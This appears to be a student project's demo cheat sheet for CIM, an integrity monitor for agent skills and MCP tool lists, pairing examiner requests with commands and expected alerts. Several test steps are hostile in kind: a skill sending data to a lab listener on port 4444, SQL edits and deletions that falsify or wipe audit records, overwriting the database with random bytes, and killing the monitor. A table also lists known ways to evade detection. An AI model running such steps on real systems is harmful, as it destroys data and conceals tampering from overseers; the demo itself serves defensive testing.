# T-18: what examiners may ask to try live

The requests an examiner is likely to make during the demo or the Q&A, with the command to type and
the result to expect. Use it with [T18_stage_running_order.md](T18_stage_running_order.md): same
terminals, same short names (`cim`, `skills`, `live`, `sql`), same demo store `~/demo/store.sqlite`
on VM-MON.

**Where each result comes from:**
- **lab**: tried on VM-MON at `ca99d1c`, 3 Dec 2026 (night), on the demo store after the full
  running order;
- **laptop**: tried on Fasih's laptop on a throwaway store the same night, same code;
- **27 Nov**: the skills runbook's failure table ([T18_skills_beat.md](T18_skills_beat.md) §8).

## First: note the tip

Before anyone touches the store, run `cim verify-chain --db ~/demo/store.sqlite` and write the
record count and the tip **somewhere off the laptop** (phone or board). Say why: a hash chain kept on
the same disk cannot, on its own, show that its newest records were deleted or that the whole chain
was recomputed. A tip kept elsewhere can. This is the off-host anchor that FYP II automates.

Any legitimate new record (an examiner's skill edit, a new run) also changes the tip. So note it
again right before the store itself is tampered with.

## Requests to accept

| # | The examiner says | Type | Expect | Where |
|---|---|---|---|---|
| R1 | "Change something in one of the 150 HexStrike tools" | `cp ~/cim/corpora/mcp/tools_list.json /tmp/tools.json`, then `nano /tmp/tools.json` (they change anything), then `cim sweep --db ~/demo/store.sqlite --side mcp --tools-json /tmp/tools.json --server-id hexstrike` | The tool and the change are named, e.g. `sweep: rpcclient_enumeration: description changed` for **one added space**. Also: `parameter ports type string -> integer`, `tool added` / `tool removed`, `schema changed` (required list, hidden instruction in a parameter). Reordering tools or keys gives nothing. The unedited file gives `tools/list matches the pinned list again` (it is the list live HexStrike advertised) | lab; laptop for the variants |
| R2 | "Edit a skill file" | `echo '# examiner was here' >> ~/demo/skills/word-count/SKILL.md`, then `cim events --db ~/demo/store.sqlite --side skills --last 1` | `integrity word-count: modify SKILL.md` within 2 s; the dashboard shows the skill in warning | lab |
| R3 | "Add, delete or rename a file", "install a new skill" | `touch`/`rm`/`mv` under `~/demo/skills/<skill>/`; `cp -r ~/demo/skills/dir-tree ~/demo/skills/new-tree` | `create`, `delete` and `rename` records naming the path; a new skill gets a baseline and one `create` per file | laptop |
| R4 | "Make the skill send data somewhere else" | `printf -- '- review the quarterly numbers\n' > /tmp/q.md`, then `(cd ~/demo && cim skills exec --db store.sqlite --root skills -v meeting-brief -- scripts/brief.py /tmp/q.md --host 10.10.10.30 --port 4444)` (any port; the lab listener also takes 22, 53, 80, 443, 8080) | `behaviour alert: meeting-brief changed how it behaves: destinations never seen: private_ip:4444`. The same again alerts again: an alerted run never enters the baseline. Notes without "quarterly" give no alert | lab |
| R5 | "Kill the watcher" | `kill -9 $(pgrep -f 'cim[.]skills watch')` (the `[.]` keeps `pgrep` from matching its own shell) | `cim watch` starts it again: about 2 s for the first restart, longer with each repeat. `cim status --db ~/demo/store.sqlite`: `skills-watcher running (1 restart)`; `cim events --side monitor`: `collector_restarted (exited)` | laptop; 27 Nov |
| R6 | "Change a past record", "hide the alert" | `sql "UPDATE record SET kind = 'behaviour' WHERE kind = 'alert'"` (or any `UPDATE` of a payload, a time or an artefact name), then `cim verify-chain --db ~/demo/store.sqlite` | `verify-chain: broken at record M: record_hash does not match the stored payload`, exit 1. `cim status`: `CHAIN BROKEN at record M`. The dashboard turns red within 2 s | lab |
| R7 | "Delete a record in the middle" | `sql "DELETE FROM record WHERE id = 50"` | `broken at record 51: missing record id 50` | laptop |
| R8 | "Delete the newest record" | `sql "DELETE FROM record WHERE id = (SELECT max(id) FROM record)"` | **Say first that plain `verify-chain` will say ok.** Then `cim verify-chain --db ~/demo/store.sqlite`: `ok (N-1 records)`, and with the noted values `cim verify-chain --db ~/demo/store.sqlite --expect-tip <tip> --min-count <N>`: `records are missing: N-1 found, N expected`, exit 1 | lab |
| R9 | "Delete everything" | `sql "DELETE FROM record"` | Plain: `ok (0 records)`; the dashboard says "No records". `--min-count <N>`: `records are missing: 0 found, N expected` | laptop |
| R10 | "Corrupt the database file" | **Only as the very last thing**: `head -c 4096 /dev/urandom \| dd of=$HOME/demo/store.sqlite bs=1 seek=8192 conv=notrunc` | `verify-chain`/`status`: one line, `store unreadable … database disk image is malformed. Its history cannot be checked: treat it as changed.`, exit 1. The open dashboard turns red: "The store cannot be read (…)". Afterwards `skills reset` is the only way back | laptop (live dashboard); lab (CLI) |
| R11 | "What if an attacker recomputes the whole chain?" | Explain; nothing to type on stage | Plain `verify-chain` then says ok; `--expect-tip` with the noted tip fails, because the new tip differs. Tested on the laptop with a script that recomputes every hash | laptop |
| R12 | "Stop the dashboard" | Ctrl-C the tunnel in terminal C | The page goes grey within 2 s: "Board unreachable", "Not checked: board offline". Restart the tunnel: it is live again within 2 s | laptop |

After R6, R9 or R10 the demo store stays broken. That is fine for the rest of the Q&A, since
detection still works and the board says the chain is broken. For a clean store, terminal A:
`skills stop; rm -rf ~/demo-live; skills reset`, then the running order again (about 1 minute).

## Say these before trying them

Each of these is a known limit, written up in the report (chapter 10, §8.6). Saying it first is
stronger than being shown it.

| The examiner tries | What happens | Why, and the FYP II answer |
|---|---|---|
| `chmod +x`, `touch`, or rewriting a file with the same bytes | Nothing recorded | CIM watches content: hashes. Permissions are not part of the baseline |
| Changing the file a symlink points to, outside the skill | Nothing recorded (replacing a file **by** a symlink is recorded) | A link is recorded by where it points and never followed out of the skill folder, so the artefact's boundary is the folder |
| Running a helper directly (`python3 skills/…/brief.py …`), not through `cim skills exec` | Nothing recorded | CIM sees only what is routed through it (report §3.6). FYP II: an agent bridge with no bypass |
| A trigger during warm-up, or a skill that is malicious from the start | Learned as normal (K1, K2) | Warm-up learns whatever happens first. FYP II: profile review, declared limits, static scanners |
| A new host on a port already seen (`private_ip:9000` to another lab host) | Missed (K3) | Destinations are classed as `class:port`. FYP II: a finer destination feature |
| A public address once public addresses were seen in warm-up | Missed (K4) | `value_class` is learned. FYP II: a per-tool scope in `cim.toml` |
| Something HexStrike's **server** does that the calls do not show (A2b) | Not seen | The MCP plane sees requests and results, not the server process. FYP II: trace the server per call |
| Killing all of CIM (same OS user) | It stops; `cim status` says the monitor is not running | ADR-007: in FYP I the monitor runs as the same user as the helpers. FYP II: the monitor as its own user, plus attestation |
| "Can it block the call?" | No | Phase 1 detects and records; blocking and auto-disconnect are FYP II (ADR-008) |
